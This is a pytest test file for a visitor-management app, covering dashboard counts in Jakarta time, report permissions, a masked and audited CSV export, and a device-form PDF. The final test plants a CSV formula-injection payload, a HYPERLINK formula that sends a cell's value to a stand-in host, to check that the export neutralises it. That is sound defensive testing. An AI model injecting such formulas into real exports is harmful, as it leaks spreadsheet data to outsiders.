from datetime import UTC, date, datetime

import pytest

from app.audit.models import AuditEvent
from app.core import clock
from app.visits.models import Attendance, VisitDevice
from tests.conftest import auth_header, make_user, make_visit

NOW = datetime(2026, 10, 28, 3, 0, tzinfo=UTC)  # 10:00 WIB


@pytest.fixture(autouse=True)
def fixed_now(monkeypatch):
    monkeypatch.setattr(clock, "now", lambda: NOW)


def checkin(db, visit, iso_in, iso_out=None):
    db.add(
        Attendance(
            visit_request_id=visit.id,
            checked_in_at=datetime.fromisoformat(iso_in),
            checked_out_at=datetime.fromisoformat(iso_out) if iso_out else None,
        )
    )
    db.flush()


def test_dashboard_counts_in_jakarta_time(client, db):
    make_visit(db, start_date=date(2026, 10, 28))  # pending
    inside = make_visit(db, start_date=date(2026, 10, 28), status="APPROVED")
    checkin(db, inside, "2026-10-28T01:00:00+00:00")
    left = make_visit(db, start_date=date(2026, 10, 27), status="APPROVED")
    checkin(db, left, "2026-10-26T17:30:00+00:00", "2026-10-27T05:00:00+00:00")  # 00:30 WIB on the 27th
    body = client.get("/api/v1/dashboard", headers=auth_header(make_user(db, "SECURITY"))).json()
    assert (body["pending"], body["inside"]) == (1, 1)
    assert body["expected_today"] == 1  # approved & valid today: `inside`
    by_day = {d["date"]: d["count"] for d in body["last7"]}
    assert by_day["2026-10-27"] == 1 and by_day["2026-10-28"] == 1 and len(body["last7"]) == 7
    assert body["month_visits"] == 2
    assert [v["status"] for v in body["pending_list"]] == ["PENDING"]


def test_report_filters_and_requires_permission(client, db):
    a = make_visit(db, start_date=date(2026, 10, 20), status="APPROVED")
    checkin(db, a, "2026-10-20T02:00:00+00:00", "2026-10-20T08:00:00+00:00")
    make_visit(db, start_date=date(2026, 9, 1), status="APPROVED")
    assert client.get("/api/v1/reports/visits", headers=auth_header(make_user(db, "SECURITY"))).status_code == 403
    h = auth_header(make_user(db, "SEKSI_PKL"))
    body = client.get("/api/v1/reports/visits", params={"from": "2026-10-01", "to": "2026-10-31"}, headers=h).json()
    assert body["total"] == 1
    row = body["items"][0]
    assert row["ticket_code"] == a.ticket_code and row["first_check_in"].startswith("2026-10-20T02:00")
    assert "•" in row["visitor_id_masked"]


def test_csv_export_masked_bom_and_audited(client, db):
    v = make_visit(db, start_date=date(2026, 10, 20), status="APPROVED")
    user = make_user(db, "SEKSI_PKL")
    r = client.get(
        "/api/v1/reports/visits.csv", params={"from": "2026-10-01", "to": "2026-10-31"}, headers=auth_header(user)
    )
    assert r.status_code == 200 and r.headers["content-type"].startswith("text/csv")
    assert r.content.startswith(b"\xef\xbb\xbf") and v.ticket_code in r.text
    assert "3174" not in r.text.replace("3174 ••••", "")  # never the full NIK
    e = db.query(AuditEvent).filter_by(action="EXPORT", actor_user_id=user.id).one()
    assert e.detail["from"] == "2026-10-01" and e.detail["rows"] == 1


def test_device_form_pdf(client, db):
    h = auth_header(make_user(db, "SECURITY"))
    plain = make_visit(db)
    assert client.get(f"/api/v1/visits/{plain.id}/device-form.pdf", headers=h).status_code == 404
    v = make_visit(db, status="APPROVED")
    db.add(VisitDevice(visit_request_id=v.id, type="Laptop", brand="Dell", purpose="Konfigurasi"))
    db.flush()
    r = client.get(f"/api/v1/visits/{v.id}/device-form.pdf", headers=h)
    assert r.status_code == 200 and r.content.startswith(b"%PDF") and r.headers["content-type"] == "application/pdf"


def test_csv_neutralises_formulas_from_kiosk_input(client, db):
    from app.visitors.models import Visitor

    v = make_visit(db, start_date=date(2026, 10, 20), status="APPROVED")
    db.get(Visitor, v.visitor_id).name = '=HYPERLINK("http://x/?"&A2,"klik")'
    db.flush()
    r = client.get(
        "/api/v1/reports/visits.csv",
        params={"from": "2026-10-01", "to": "2026-10-31"},
        headers=auth_header(make_user(db, "SEKSI_PKL")),
    )
    assert "'=HYPERLINK" in r.text and ",=HYPERLINK" not in r.text and '"=HYPERLINK' not in r.text
